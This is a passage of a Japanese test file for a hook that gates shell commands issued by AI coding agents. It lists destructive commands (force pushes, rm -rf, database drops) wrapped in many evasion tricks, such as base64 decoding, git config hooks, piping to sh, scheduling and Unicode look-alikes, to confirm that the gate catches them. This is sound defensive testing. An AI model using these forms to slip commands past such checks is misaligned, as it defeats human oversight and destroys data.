// hook の関門のモジュール（tools/lib/command-gate.mjs と tools/lib/danger-words.mjs）。
// 確かめること: 関門で塞がる項目の題の形と見つかった反例が承認になる、日常の形は何もしない、
// 今の deny の試験の入力で語が見つからないのは無人の drive だけで止める語だけ、大きさの検査、規則と閉じた一覧の細部。
import './helpers/real-node-env.mjs';
import assert from 'node:assert/strict';
import test from 'node:test';
import { existsSync, readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';
import { DATABRICKS_READ, LIMITS, MARKS, NAME_QUOTED_MARKS, NAME_RANGES, gateOf, gateOfShells, limitOf, scanCommand, sizeOf } from '../tools/lib/command-gate.mjs';
import { dangerOf } from '../tools/lib/danger-words.mjs';
import { TITLE_FORMS } from './fixtures/command-gate/title-forms.mjs';
import { DATABRICKS_HIDDEN, SUBCOMMAND_GUARDED } from './fixtures/command-gate/review-forms.mjs';

const ch = code => String.fromCharCode(code);
const EN_DASH = ch(0x2013), RIGHT_DOUBLE = ch(0x201D);
const PRODUCT = { frozen: [] };
const show = result => JSON.stringify({ action: result.action, kind: result.kind, limit: result.limit, groups: result.groups, marks: result.marks });
const label = (shell, text) => `[${shell}] ${JSON.stringify(text.length > 300 ? `${text.slice(0, 300)}…（${text.length} 字）` : text)}`;
// 承認（対話では ask、無人では deny）になることを確かめる。certain が真の大きさの打ち切りは対話でも deny。
function assertGated(shell, text, { product = null, interactive = 'ask' } = {}) {
  const talk = gateOf(text, { shell, product });
  assert.equal(talk.action, interactive, `${label(shell, text)} の対話の判定 → ${show(talk)}`);
  assert.ok(talk.groups.length > 0 || talk.oversize, `${label(shell, text)} に危険な語の組が無い → ${show(talk)}`);
  assert.match(talk.reason ?? '', talk.oversize ? /長すぎて判定できない。分けて実行する/ : /分けて単純な形で書き直せば自動で判定できます/, `${label(shell, text)} の理由の文`);
  const alone = gateOf(text, { shell, product, unattended: true });
  assert.equal(alone.action, 'deny', `${label(shell, text)} の無人の判定 → ${show(alone)}`);
}
function assertNone(shell, text, { product = null } = {}) {
  for (const unattended of [false, true]) {
    const result = gateOf(text, { shell, product, unattended });
    assert.equal(result.action, 'none', `${label(shell, text)}（unattended: ${unattended}）→ ${show(result)}`);
  }
}

// ---- 設計の仕分けの表で「関門で塞がる」39 件の題の形 ----
// 表は tests/fixtures/command-gate/title-forms.mjs（hook の試験 tests/hook-gate.test.mjs と共有する）。

test('関門で塞がる 39 件の項目の題の形が、対話では ask・無人では deny になる', () => {
  const items = new Set(TITLE_FORMS.map(([item]) => item));
  assert.equal(items.size, 39, '題の形の項目の数');
  for (const [, shell, text, product] of TITLE_FORMS) assertGated(shell, text, { product: product ? PRODUCT : null });
});

test('直接の databricks -FilePath x apps deploy a は読み切れる形なので関門では何もしない（今の細かい判定の範囲）', () => {
  // 印の無い形は、設計の方式（危険な語の組と読み切れない印の両方）では承認にならない。databricks の旗の読み方は今の判定（レーン B）で直す。
  // 設計の基準 (2)。この形は関門では閉じない。
  const result = gateOf('databricks -FilePath x apps deploy a', { shell: 'powershell' });
  assert.equal(result.action, 'none', show(result));
  assert.ok(result.groups.some(group => group.id === 'databricks'), show(result));
  assert.deepEqual(result.marks, []);
});

test('題のままの deno eval "Deno.writeTextFileSync(\'x\',\'\')" は管理ファイルの名前が無いので組が無く、何もしない', () => {
  // 印（インタプリタへの文字列）は付くが、管理ファイルの組は守る場所か管理ファイルの名前が要る。'x' はどちらでもないので組が無いのが正しい。
  for (const product of [null, PRODUCT]) {
    const result = gateOf(`deno eval "Deno.writeTextFileSync('x','')"`, { product });
    assert.equal(result.action, 'none', show(result));
    assert.deepEqual(result.groups, [], show(result));
  }
});

// ---- 試作の証拠 cases-output.txt の 77 件（ASK）と日常の 15 件 ----
const EVIDENCE_ASK = [
  ['bash', "python - <<'EOF'\nimport os\nos.system('git push --force')\nEOF"],
  ['bash', `echo "\${x:-"'"}"; git push --force; echo "'"`],
  ['bash', `git push ${EN_DASH}${EN_DASH}force`],
  ['bash', 'echo git push --force | sh'],
  ['bash', 'f() { rm "$@"; }; f harness/router.json'],
  ['powershell', '@(git push --force)'],
  ['powershell', '@{a = git push --force}'],
  ['bash', 'false && cd apps; npm run deploy'],
  ['bash', 'cd apps || npm run deploy'],
  ['bash', 'npx -c "git push --force"'],
  ['cmd', "echo 'a & databricks bundle deploy -t prod & '"],
  ['powershell', "Start-Process git '-c x.y=1 push origin main'"],
  ['bash', "git -c alias.x='reset --hard' x"],
  ['bash', 'cd harness; popd; rm router.json'],
  ['bash', 'mv apps q; cd q; npm run deploy'],
  ['bash', 'npm -w apps/x run deploy'],
  ['cmd', 'if 1==1 @npm run deploy'],
  ['bash', 'sudo -R / git push --force'],
  ['bash', 'git -c core.fsmonitor="rm -rf tools" status'],
  ['bash', 'git -c core.pager="git push --force origin main" log'],
  ['bash', 'git config core.fsmonitor "rm -rf tools"'],
  ['bash', 'git config alias.st "!git push --force origin main"'],
  ['bash', `concurrently "g''it push --force origin main"`],
  ['bash', `npm-run-all "g''it push --force origin main"`],
  ['bash', 'git difftool -y -x "git push --force origin main" HEAD'],
  ['bash', 'git fetch --upload-pack="git push --force origin main" origin'],
  ['bash', 'make --eval="all: ; git push --force" all'],
  ['bash', 'CDPATH=other cd apps && npm run deploy'],
  ['cmd', 'cd.. & npm run deploy'],
  ['cmd', 'cd=apps & npm run deploy'],
  ['powershell', 'cd.. ; npm run deploy'],
  ['bash', 'cd /tmp/apps && npm run release'],
  ['powershell', 'Remove-Item //localhost/C$/p/harness/router.json'],
  ['powershell', `Write-Output "abc${RIGHT_DOUBLE} ; git push --force origin main ; ${RIGHT_DOUBLE}def"`],
  ['bash', 'git rebase --exec "git push --force origin main" main'],
  ['bash', `rails db:drop:all${'; true'.repeat(250)}`, 'deny'],
  ['bash', 'git config pager.log "git push --force origin main"'],
  ['bash', 'git config merge.x.driver "rm -rf tools"'],
  ['bash', 'git config set alias.st "!git push --force origin main"'],
  ['bash', 'git config --file .git/config core.pager "git push --force"'],
  ['bash', 'vim -c "!git push --force origin main" -c q x'],
  ['bash', 'echo "git push --force origin main" | at now'],
  ['bash', 'echo "git push --force origin main" | crontab -'],
  ['bash', 'echo "git push --force origin main" > x.sh && ./x.sh'],
  ['bash', "printf 'x:\\n\\tgit push --force origin main' | make -f -"],
  ['bash', "cat <<'EOF' | at now\ngit push --force origin main\nEOF"],
  ['bash', "cat <<'EOF' | sh\ngit push --force origin main\nEOF"],
  ['powershell', 'Write-Output "git push --force origin main" | Out-File x.ps1; ./x.ps1'],
  ['bash', 'git commit $(echo LS1uby12ZXJpZnk= | base64 -d) -m x'],
  ['bash', 'git pull $F origin main'],
  ['bash', 'npm run deploy -ws'],
  ['bash', 'npm run deploy --workspaces'],
  ['bash', 'pnpm -m run deploy'],
  ['bash', 'turbo run deploy'],
  ['bash', 'nx run-many -t deploy'],
  ['bash', 'lerna run deploy'],
  ['powershell', 'Write-Output "a`" x" ; git push --force origin main ; "y"'],
  ['bash', 'tmux new-session -d "git push --force origin main"'],
  ['bash', 'chronic git push --force origin main'],
  ['bash', 'tmux new-session -d "npm run release"'],
  ['bash', 'chronic npm run release'],
  ['powershell', 'Write-Output "git push --force origin main" | Format-Table @{e={& ([scriptblock]::Create($_))}}'],
  ['powershell', 'Write-Output "git push --force origin main" | Sort-Object {iex $_}'],
  ['bash', 'echo "git push --force origin main" | sort -S 1 --compress-program=sh'],
  ['bash', 'ag --pager "git push --force origin main; cat" foo'],
  ['bash', 'rg --pre ./x.sh "git push --force" .'],
  ['bash', 'echo "x: ; git push --force origin main" > Makefile && make x'],
  ['bash', "printf 'x:\\n\\tgit push --force origin main\\n' > Makefile && make x"],
  ['bash', "cat > Makefile <<'EOF'\nx:\n\tgit push --force origin main\nEOF\nmake x"],
  ['bash', 'echo "git push --force origin main" > x.sh && bash "x.sh"'],
  ['cmd', 'echo git push --force origin main > x.bat & x.bat'],
  ['powershell', 'Write-Output "git push --force origin main" > x.ps1; pwsh -File "x.ps1"'],
  ['bash', 'git status; chronic git push --force origin main'],
  ['bash', 'git status && poetry run git push --force origin main'],
  ['bash', 'rm a.txt; chronic rm -rf tools'],
  ['bash', 'chronic dropdb x'],
  ['bash', 'git config fetch.prune true && git fetch origin main:main'],
];
const EVERYDAY = [
  ['bash', "git commit -m \"$(cat <<'EOF'\nfix: git push --force を止める\n\nCo-Authored-By: x\nEOF\n)\""],
  ['bash', "cat > a.py <<'EOF'\nimport os\nos.system('rm -rf build')\nEOF"],
  ['bash', 'git push origin main'],
  ['bash', 'cd apps && npm run deploy'],
  ['bash', 'npm test 2>&1 | tail -20'],
  ['bash', 'rm -rf node_modules && npm ci'],
  ['powershell', 'Get-Content a.txt -Encoding utf8 | Select-Object -First 5'],
  ['bash', 'git log --oneline -5; git status --short'],
  ['bash', 'git config user.email a@example.com'],
  ['bash', 'git config --get user.name'],
  ['bash', 'npm --prefix apps/x run test -- --watch=false'],
  ['bash', 'echo "done" > notes.txt'],
  ['bash', 'node scripts/item.mjs set HM-1 --note "git push --force を止めた"'],
  ['bash', 'grep -n "rm -rf\\|git push --force" tools/x.mjs'],
  ['bash', 'gh pr create --title "x" --body "git push --force の扱い"'],
];

test('試作の証拠で ASK になった 77 件（見つかった反例を含む）が、対話では ask・無人では deny になる', () => {
  assert.equal(EVIDENCE_ASK.length, 77);
  // rails db:drop:all に ; true を 250 個足した形は大きさの上限の外で、確実な組（db）が見えるので対話でも deny（設計の方式の 1）。
  for (const [shell, text, interactive] of EVIDENCE_ASK) assertGated(shell, text, { interactive: interactive ?? 'ask' });
});

test('試作の証拠で ASK にならなかった日常の形 15 件は、対話でも無人でも何もしない', () => {
  assert.equal(EVERYDAY.length, 15);
  for (const [shell, text] of EVERYDAY) assertNone(shell, text);
});

test('日常の形は案件（管理ファイルの組を当てる時）でも何もしない', () => {
  for (const [shell, text] of EVERYDAY) assertNone(shell, text, { product: PRODUCT });
});

test('移行ツールの全消去と gh の強制の語が関門の表にある（DB の全消去・GitHub）', () => {
  const ids = (text, shell = 'bash') => dangerOf(text, { shell }).groups.map(group => group.id);
  for (const text of ['flyway clean', 'liquibase dropAll', 'goose reset', 'migrate -database "$DB" drop -f', 'sqlx database drop', 'sqlx database reset', 'diesel database reset']) {
    assert.ok(ids(text).includes('db'), `${text} → ${ids(text)}`);
    assertGated('bash', `chronic ${text}`);
  }
  for (const text of ['gh pr checkout 12 --force', 'gh repo sync --force']) {
    const groups = dangerOf(text).groups;
    assert.ok(groups.some(group => group.id === 'gh' && group.certain), `${text} → ${JSON.stringify(groups)}`);
    assertGated('bash', `chronic ${text}`);
  }
});

// gh の既定の別名 co（pr checkout）も gh の行の語にする。起点（anchors）は gh のまま広げない。
test('包んだ gh co 12 --force は確実な組になり、対話では ask・無人では deny（印の無い直接の形は何もしない）', () => {
  for (const text of ['gh co 12 --force', 'gh co -f 12']) {
    const groups = dangerOf(text).groups;
    assert.ok(groups.some(group => group.id === 'gh' && group.certain), `${text} → ${JSON.stringify(groups)}`);
    for (const shell of ['bash', 'powershell']) assertGated(shell, `chronic ${text}`);
  }
  // 印の無い直接の形は関門では何もしない（今の判定が止める）。
  for (const text of ['gh co 12 --force', 'gh pr checkout 12 --force', 'gh repo sync --force', 'gh co 12', 'gh pr list']) assertNone('bash', text);
});

test('移行ツールの全消去で足した形（goose down-to 0・migrate down -all・diesel の --all・dbmate・Atlas・Maven・Gradle）が関門の表にあり、普段の形は組にならない', () => {
  const ids = (text, shell = 'bash') => dangerOf(text, { shell }).groups.map(group => group.id);
  const added = ['goose -dir m postgres x down-to 0', 'migrate -path m -database x down -all', 'migrate -database x down --all', 'diesel migration redo --all',
    'diesel migration revert -a', 'dbmate drop', 'dbmate -u x drop', 'atlas schema clean -u x', 'mvn flyway:clean', './mvnw liquibase:dropAll',
    'mvn org.flywaydb:flyway-maven-plugin:10.0.0:clean', 'mvn flyway:clean@local', 'mvn liquibase:dropAll@dev', 'gradle flywayClean', './gradlew :db:flywayClean'];
  for (const text of added) {
    assert.ok(ids(text).includes('db'), `${text} → ${ids(text)}`);
    for (const shell of ['bash', 'powershell']) assertGated(shell, `chronic ${text}`);
  }
  // 移行の適用・状態の表示・1 つ戻す形と、ビルドの clean は db の組にならない（包んでも関門では何もしない）。
  const everyday = ['flyway migrate', 'flyway info', 'liquibase update', 'goose up', 'goose status', 'goose down', 'goose down-to 20240101000000',
    'migrate -path m -database x up', 'migrate -database x down 1', 'sqlx migrate run', 'diesel migration run', 'diesel migration redo', 'dbmate up', 'dbmate down',
    'atlas schema apply -u x', 'mvn clean install', 'mvn flyway:migrate', 'gradle clean build', './gradlew flywayMigrate'];
  for (const text of everyday) {
    assert.ok(!ids(text).includes('db'), `${text} → ${ids(text)}`);
    assertNone('bash', text);
    assertNone('bash', `chronic ${text}`);
  }
  // Gradle の -x・--exclude-task の値は除くタスクなので、関門でも組にしない（直接でも包んでも何もしない）。
  for (const text of ['gradle build -x flywayClean', './gradlew build --exclude-task flywayClean']) {
    assertNone('bash', text);
    assertNone('bash', `chronic ${text}`);
  }
});

// mvn・gradle・dbmate・atlas を db の組の起点（規則 1 で段の先頭と比べる名前）にすると、
// その段の db の語が印にならず、承認に回すべき「ビルド道具の引数に別の DB の全消去を書いた形」が何もしなくなる。
// 起点にはせず、語の組だけで拾う。最終の判定（hook-policy の policyJudgment）は tests/hook-gate.test.mjs で確かめる。
const BUILD_TOOL_HOSTED_RESETS = ['mvn exec:exec -Dexec.executable=dropdb -Dexec.args=app_dev', 'mvn exec:exec -Dexec.executable=flyway -Dexec.args=clean',
  './mvnw exec:exec -Dexec.executable=goose -Dexec.args=reset', 'mvn exec:exec -Dexec.executable=rails -Dexec.args=db:drop', 'mvn exec:exec -Dexec.executable=mysqladmin -Dexec.args=drop',
  'gradle exec -Pcmd=dropdb', 'dbmate dropdb x', 'atlas rails db:drop'];

test('ビルド道具・dbmate・atlas の引数に書いた DB の全消去は、対話では ask・無人では deny（起点にしない）', () => {
  for (const shell of ['bash', 'powershell']) for (const text of BUILD_TOOL_HOSTED_RESETS) assertGated(shell, text);
});

// Gradle の -x の除外を、語を小文字にしてから・道具を見ずに当てていたので、Maven の -X（デバッグの旗）の後ろの
// flyway:clean も除いていた。除くのは、その語の前の最も近いビルド道具が gradle・gradlew の時の -x（小文字だけ）と --exclude-task だけ。
const MAVEN_DEBUG_RESETS = ['mvn exec:exec -Dexec.executable=mvn -Dexec.args=-X,flyway:clean', "mvn exec:exec -Dexec.executable=mvn -Dexec.args='-X flyway:clean'",
  "gradle run --args='mvn -X flyway:clean'"];

test('Maven の -X の後ろの全消去は除かず、Gradle の -x・--exclude-task の値だけを除く', () => {
  for (const shell of ['bash', 'powershell']) for (const text of MAVEN_DEBUG_RESETS) assertGated(shell, text);
  // 除くタスクと同じ名前を別に実行する形・-x の値が別のタスクの形は組にする（包めば承認に回る）。
  for (const text of ['gradle -x flywayClean flywayClean', './gradlew --exclude-task=flywayClean flywayClean', 'gradle -x build flywayClean', 'gradle build -X flywayClean',
    'gradlew.bat build --exclude-task flywayClean flywayClean']) {
    assert.ok(dangerOf(text).groups.some(group => group.id === 'db'), text);
    assertGated('bash', `chronic ${text}`);
  }
  // Gradle の除くタスクだけの形は、直接でも包んでも何もしない（gradlew.bat・大文字の名前の道具でも）。
  for (const text of ['gradle build -x flywayClean', './gradlew build --exclude-task flywayClean', 'gradlew.bat build -x flywayClean', 'GRADLE build -x :db:flywayClean']) {
    assertNone('bash', text);
    assertNone('bash', `chronic ${text}`);
  }
});

// ---- 規則と閉じた一覧の細部 ----
test('規則 1・2 に当たる時は、ランナーの名前だけで組とみなす（別名・組込みでない名前）', () => {
  for (const text of ['tmux new-session -d "npm rum release"', 'tmux new-session -d "yarn release"', 'chronic yarn release', 'chronic npm stop',
    'chronic pnpm stop', 'chronic bun release', 'chronic npm urn release', 'chronic npm tst', 'chronic npm install-test', 'tmux new-session -d "bun x release"']) assertGated('bash', text);
  // 読み切れる形のランナーの呼び出しは今の判定に任せる（何もしない）。
  for (const text of ['npm run build', 'yarn test', 'pnpm install', 'bun test', 'npm ci']) assertNone('bash', text);
});

test('道具と旗の閉じた一覧の引数は素の語だけ。( ) $ ` @ <( >( を含めば一覧の外、-Property の値は名前だけ', () => {
  for (const text of ['$sb = {. ([scriptblock]::Create($_))}; Write-Output "git push origin +main" | Sort-Object -Property $sb',
    "Write-Output \"git push origin +main\" | Sort-Object -Property ([scriptblock]::Create('git push origin +main'))",
    'Write-Output (git push origin +main)', 'Write-Output @(git push origin +main)', 'Write-Output "git push origin +main" | Sort-Object -Property a$b']) assertGated('powershell', text);
  for (const text of ['echo <(git push origin +main)', 'echo <(dropdb prod)', 'echo `git push origin +main`']) assertGated('bash', text);
  // 名前だけの -Property は一覧の中（データの位置のまま）。
  assertNone('powershell', 'Write-Output "git push origin +main" | Sort-Object -Property Name,Length');
});

test('リダイレクトの行き先が素のパスでなければ（>( <(）出力は外へ流れる', () => {
  assertGated('bash', 'echo "git push origin +main" > >(sh)');
  assertGated('bash', 'echo "dropdb prod" > >(bash)');
  assert.equal(scanCommand('echo "git push origin +main" > >(sh)').flowsOut, true);
  assert.equal(scanCommand('echo "git push origin +main" > out.txt').flowsOut, false);
});

test('cmd で書いた後に許すのは組込みの dir・echo・type だけ（書き込み先の名前のプログラムが先に探される）', () => {
  for (const text of ['echo git push origin +main > findstr.bat & findstr x a.txt', 'echo dropdb prod > true.bat & true', 'echo git push --force > sort.bat & sort a.txt']) assertGated('cmd', text);
  assert.equal(scanCommand('echo git push origin +main > a.txt & type a.txt', { shell: 'cmd' }).flowsOut, false);
  assertNone('cmd', 'echo git push origin +main > a.txt & type a.txt');
});

test('- で始まる引用はデータにせず、文言の旗は下位コマンドごとに閉じる', () => {
  assertGated('bash', 'git fetch -m "--upload-pack=git push --force origin main" origin');
  assertGated('bash', 'git fetch -m "--upload-pack=dropdb prod" origin');
  // 文言の旗の値が - で始まる時はデータにしない。
  assert.deepEqual(scanCommand('git commit -m "--no-verify" x').dataSpans, []);
  // 文言の旗の持ち主でない下位コマンド（git log・gh api）の -m・--title はデータにしない。
  assert.deepEqual(scanCommand('git log -m "rm -rf x"').dataSpans, []);
  assert.deepEqual(scanCommand('gh api --title "rm -rf x"').dataSpans, []);
  for (const text of ['git commit -m "git push --force の扱い"', 'git tag -a v1 -m "git reset --hard"', 'git merge --message "rm -rf x" topic', 'git notes add -m "git push --force"',
    'git stash push -m "git clean -fdx"', 'gh issue create --title "x" --body "rm -rf tools"', 'gh release create v1 --title "git push --force"']) assertNone('bash', text);
});

test('npm run release に ; true を 250 個足した入力は、大きさの上限の外で確実な組が見えるので対話でも deny', () => {
  const text = `npm run release${'; true'.repeat(250)}`;
  const result = gateOf(text);
  assert.equal(result.action, 'deny', show(result));
  assert.equal(result.oversize, true);
  assert.equal(result.limit, 'segments');
  assert.equal(result.certain, true);
  assert.ok(result.groups.some(group => group.id === 'script' && group.certain), show(result));
  assert.equal(gateOf(text, { unattended: true }).action, 'deny');
  // 確実な組の無い長い入力は対話では ask。
  assert.equal(gateOf(`git status${'; true'.repeat(250)}`).action, 'ask');
});

test('文言の旗の持ち主のインタプリタは node・python・python3・py・deno・bun に閉じ、第 1 引数が実行するファイルの時だけ', () => {
  for (const program of ['node scripts/item.mjs', 'python tools/x.py', 'python3 x.py', 'py x.py', 'deno x.ts', 'bun scripts/x.mts', 'node ./tools/harness.mjs', 'node x.cjs', 'node x.js', 'deno x.mts']) {
    assertNone('bash', `${program} set --note "git push --force を止めた"`);
  }
  for (const text of ['ruby scripts/x.rb --note "git push --force"', 'perl x.pl --note "git push --force"', 'php x.php --summary "rm -rf tools"',
    'bun x cowsay --note "git push --force"', 'deno eval x --note "git push --force"', 'node --require x scripts/a.mjs --note "git push --force"', 'node -r x.mjs --note "git push --force"']) assertGated('bash', text);
});

// ---- ハーネスの CLI の答えの旗（要件定義の記録の下位コマンドごとに閉じる）----
// 実機で安全確認に止まったコマンドの原文（2026-12-10・12-15。Claude Code の Bash が 2 件、GitHub Copilot の powershell が 3 件）。
// パスの中の利用者のフォルダーの名前を user0 に、作業フォルダーの名前を sample に置き換えた（どちらも字数は同じ）。ほかは原文のまま。
const REAL_ANSWER_COMMANDS = [
  ['bash', "cd \"C:/Users/user0/AppData/Local/Temp/claude/s/194421874616/scratchpad/sample/sales-claude\" && I=20261210-074747-169-地域別売上の異常検知\nnode tools/harness.mjs intake brief set --id $I --item B-01 --answer \"毎月の営業会議の前に、前の年より落ちている支社を見つけ、その支社長に理由を聞き、訪問強化や販促などの対策を決める。先月は九州の落ち込みに会議の場で初めて気づき、対応が1か月遅れた。\" --via chat --quote \"毎月の営業会議の前に、前の年より落ちている支社を見つけて、その支社長に理由を聞き、訪問の強化や販促などの対策を決めます。先月は九州の落ち込みに会議の場で初めて気づいて、対応が1か月遅れました。\" 2>&1 | tail -3\nnode tools/harness.mjs intake brief set --id $I --item B-02 --answer \"営業責任者1人と営業企画3人。毎月の営業会議の前と、週1回の確認で使う。\" --via chat --quote \"営業責任者1人と営業企画の3人です。毎月の営業会議の前と、週に1回の確認で使います。\" 2>&1 | tail -3\nnode tools/harness.mjs intake brief set --id $I --item B-04 --answer \"Databricks の sales.monthly_sales テーブル。管理は情報システムの田中さん。\" --via chat --quote \"Databricks の sales.monthly_sales というテーブルにあります。管理は情報システムの田中さんです。\" 2>&1 | tail -3\nnode tools/harness.mjs intake brief set --id $I --item B-06 --key \"地域\" --answer \"支社。全国に8支社ある。\" --via chat --quote \"支社です。全国に8支社あります。\" 2>&1 | tail -3\nnode tools/harness.mjs intake brief set --id $I --item B-06 --key \"異常\" --answer \"分からない\" --ask \"営業企画の佐藤さん\" --via chat --quote \"分からない。営業企画の佐藤さんに聞きます。\" 2>&1 | tail -3\nnode tools/harness.mjs intake brief show --id $I 2>&1 | tail -30"],
  ['bash', "node tools/harness.mjs intake brief set --id 20261210-074747-169-地域別売上の異常検知 --item B-04 --answer \"Databricks の sales.monthly_sales というテーブルにあります。管理は情報システムの田中さんです。\" --via chat --quote \"Databricks の sales.monthly_sales というテーブルにあります。管理は情報システムの田中さんです。\" | head -3"],
  ['powershell', "$id='20261210-081653-343-地域別売上の異常分析'; node tools/harness.mjs intake brief set --id $id --item B-01 --answer '毎月の営業会議の前に、前の年より落ちている支社を見つけて、その支社長に理由を聞き、訪問の強化や販促などの対策を決めます。先月は九州の落ち込みに会議の場で初めて気づいて、対応が1か月遅れました。' --via chat --quote '毎月の営業会議の前に、前の年より落ちている支社を見つけて、その支社長に理由を聞き、訪問の強化や販促などの対策を決めます。先月は九州の落ち込みに会議の場で初めて気づいて、対応が1か月遅れました。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-02 --answer '営業責任者1人と営業企画の3人が、毎月の営業会議の前と週に1回の確認で使います。' --via chat --quote '営業責任者1人と営業企画の3人です。毎月の営業会議の前と、週に1回の確認で使います。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-03 --answer '支社ごとの前年との比較一覧と落ち込みの目印を表示する閲覧専用の範囲です。支社長への連絡、対策の記録、原因分析は今回対象外です。' --via chat --quote '見るだけにとどめます。支社ごとの前の年との比較の一覧と、落ち込みの目印までです。支社長への連絡や対策の記録、原因の分析は今回やりません。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-04 --answer 'Databricks の sales.monthly_sales テーブル。管理者は情報システムの田中さん。' --via chat --quote 'Databricks の sales.monthly_sales テーブルにあります。管理は情報システムの田中さんです。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-05 --answer '会議の前に、前年より落ちた支社が分かっている状態になれば役に立ったと言えます。' --via chat --quote '会議の前に、落ちた支社が先に分かっている状態になれば役に立ったと言えます。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-06 --key '地域' --answer '全国8支社を地域の単位とする。' --via chat --quote '地域は支社です。全国に8支社あります。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-06 --key '異常の基準' --answer '前年より落ちている支社を見つけたいが、異常と判定する落ち込みの程度は未定。' --via chat --quote '異常の基準は分からない。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief set --id $id --item B-07 --key '異常の判定基準' --answer '営業企画の佐藤さんに確認する。' --via chat --quote '営業企画の佐藤さんに聞きます。'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief show --id $id"],
  ['powershell', "node tools/harness.mjs intake brief set --id 20261210-081653-343-地域別売上の異常分析 --item B-04 --answer 'Databricks の sales.monthly_sales テーブルにあります。管理は情報システムの田中さんです。' --via chat --quote '1. 毎月の営業会議の前に、前の年より落ちている支社を見つけて、その支社長に理由を聞き、訪問の強化や販促などの対策を決めます。先月は九州の落ち込みに会議の場で初めて気づいて、対応が1か月遅れました。 2. 営業責任者1人と営業企画の3人です。毎月の営業会議の前と、週に1回の確認で使います。 3. 地域は支社です。全国に8支社あります。異常の基準は分からない。営業企画の佐藤さんに聞きます。 4. Databricks の sales.monthly_sales テーブルにあります。管理は情報システムの田中さんです。 5. 見るだけにとどめます。支社ごとの前の年との比較の一覧と、落ち込みの目印までです。支社長への連絡や対策の記録、原因の分析は今回やりません。会議の前に、落ちた支社が先に分かっている状態になれば役に立ったと言えます。'"],
  ['powershell', "node tools/harness.mjs intake brief set --id 20261215-015443-609-支社別売上異常分析 --item B-04 --key \"テーブル\" --answer \"Databricks の sales.monthly_sales テーブルを参照する。\" --via agent"],
];
// 答えの文に入りうる、危険な語を含む文（どれも実行されない）。
const ANSWER_TEXTS = ['Databricks の sales.monthly_sales というテーブルにあります', 'git push --force は使わない', 'rm -rf は禁止', 'databricks bundle deploy は人が行う', 'drop table はしない'];

test('ハーネスの CLI の答えの旗: 実機で止まった原文と、表の 3 つの下位コマンド・4 つの旗の値はデータ（bash・PowerShell、案件ありと無し、対話と無人のどれでも none）', () => {
  for (const [shell, text] of REAL_ANSWER_COMMANDS) for (const product of [null, PRODUCT]) assertNone(shell, text, { product });
  const forms = [];
  for (const answer of ANSWER_TEXTS) {
    forms.push(`node tools/harness.mjs intake answer --id x --question Q-01 --answer "${answer}"`);
    forms.push(`node tools/harness.mjs intake brief set --id x --item B-04 --answer "${answer}" --via chat --quote "${answer}"`);
    forms.push(`node tools/harness.mjs intake brief set --id x --item B-06 --key "${answer}" --answer "${answer}" --ask "${answer}"`);
    forms.push(`node tools/harness.mjs intake question add --id x --question "${answer}"`);
    // --旗=値 の形。
    forms.push(`node tools/harness.mjs intake answer --id x --answer="${answer}"`);
    forms.push(`node tools/harness.mjs intake brief set --id x --key="${answer}" --answer="${answer}" --ask="${answer}"`);
    forms.push(`node tools/harness.mjs intake question add --id x --question="${answer}"`);
    // パスの形（./・絶対パス）、前の cd、後ろの表示の道具。
    forms.push(`node ./tools/harness.mjs intake answer --id x --answer "${answer}"`);
    forms.push(`node D:/projects/sales/tools/harness.mjs intake answer --id x --answer "${answer}"`);
    forms.push(`node /d/projects/sales/tools/harness.mjs intake brief set --id x --answer "${answer}"`);
    forms.push(`cd apps/sales && node tools/harness.mjs intake answer --id x --answer "${answer}"`);
    forms.push(`node tools/harness.mjs intake brief set --id x --item B-04 --answer "${answer}" 2>&1 | tail -3`);
    forms.push(`node tools/harness.mjs intake answer --id x --answer '${answer}'`);
  }
  for (const text of forms) for (const shell of ['bash', 'powershell']) for (const product of [null, PRODUCT]) assertNone(shell, text, { product });
  // \ の区切りのパス（PowerShell・cmd の読み方。bash では \ が逃がし文字になり、今までどおり承認）。
  for (const answer of ANSWER_TEXTS) {
    for (const shell of ['powershell', 'cmd']) {
      assertNone(shell, `node .\\tools\\harness.mjs intake answer --id x --answer "${answer}"`);
      assertNone(shell, `node D:\\projects\\sales\\tools\\harness.mjs intake brief set --id x --key "${answer}"`);
    }
    assertGated('bash', `node .\\tools\\harness.mjs intake answer --id x --answer "${answer}"`);
    // cmd の読み方でも、展開（%名前%）の無い値はデータ。
    assertNone('cmd', `node tools/harness.mjs intake answer --id x --answer "${answer}"`);
  }
  // 値の語の範囲だけがデータになる（旗ごとに 1 つ）。
  assert.equal(scanCommand('node tools/harness.mjs intake brief set --key "a b" --answer "c d" --ask "e f" --via chat').dataSpans.length, 3);
  assert.equal(scanCommand('node tools/harness.mjs intake answer --answer "a b" --quote "c d"').dataSpans.length, 2);
  assert.equal(scanCommand('node tools/harness.mjs intake question add --question "a b"').dataSpans.length, 1);
  // 今までの 12 個の文言の旗は、表の下位コマンドでも表の外の下位コマンドでも今までどおり効く。
  assertNone('bash', 'node tools/harness.mjs intake answer --id x --answer "git push --force は使わない" --note "rm -rf は禁止"');
  assertNone('bash', 'node tools/harness.mjs log --summary "git push --force を止めた"');
});

test('ハーネスの CLI の答えの旗: 別のプログラム・別のスクリプト・表の外の下位コマンドと旗・見せかけのパス・node の旗が前にある形は、今までどおり承認', () => {
  const D = 'git push --force を使う';
  const gated = [
    // 別のプログラムと別のスクリプト。
    `bash x.sh --answer "${D}"`, `node scripts/x.mjs --answer "${D}"`, `node scripts/x.mjs intake answer --answer "${D}"`, `python x.py --answer "${D}"`, `python tools/harness.mjs intake answer --answer "${D}"`,
    `npx tsx tools/harness.mjs intake answer --answer "${D}"`, `databricks jobs list --answer "${D}"`, `bun tools/harness.mjs intake answer --answer "${D}"`, `deno tools/harness.mjs intake answer --answer "${D}"`,
    // 表の外の下位コマンド。
